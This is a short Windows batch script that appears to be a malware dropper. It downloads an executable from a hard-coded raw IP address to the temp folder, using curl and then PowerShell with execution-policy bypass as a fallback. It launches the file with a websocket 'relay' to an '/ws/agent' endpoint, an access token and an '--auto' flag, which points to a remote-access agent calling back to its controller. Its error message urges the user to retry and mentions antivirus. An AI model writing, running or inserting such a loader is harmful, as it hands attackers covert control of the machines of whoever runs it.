@echo off
setlocal
set "U=http://3.110.220.152:8787/a/f0a99eb175782656b9d6a6dbb95c915c"
set "F=%TEMP%\wsu-%RANDOM%.exe"
set "L=%TEMP%\wsu.log"
echo [wsu] download %U% > "%L%"
del "%F%" >nul 2>&1
curl.exe -fsSL --retry 3 --retry-delay 1 --connect-timeout 15 --max-time 90 "%U%" -o "%F%" 2>>"%L%"
if exist "%F%" for %%A in ("%F%") do if %%~zA LSS 100000 del "%F%" >nul 2>&1
if not exist "%F%" powershell -NoP -ExecutionPolicy Bypass -C "[Net.ServicePointManager]::SecurityProtocol=[Net.SecurityProtocolType]::Tls12;try{Invoke-WebRequest -UseBasicParsing '%U%' -OutFile '%F%' -TimeoutSec 60}catch{exit 1}" >>"%L%" 2>&1
if exist "%F%" for %%A in ("%F%") do if %%~zA LSS 100000 del "%F%" >nul 2>&1
if not exist "%F%" (
  echo.
  echo   Download failed - cannot reach http://3.110.220.152:8787/a/f0a99eb175782656b9d6a6dbb95c915c
  echo   Check internet / firewall / antivirus, then run this file again.
  echo   Log: %L%
  echo.
  pause
  exit /b 1
)
echo [wsu] ok %F% >> "%L%"
start "" "%F%" --relay "ws://3.110.220.152:8787/ws/agent" --token "f0a99eb175782656b9d6a6dbb95c915c" --auto
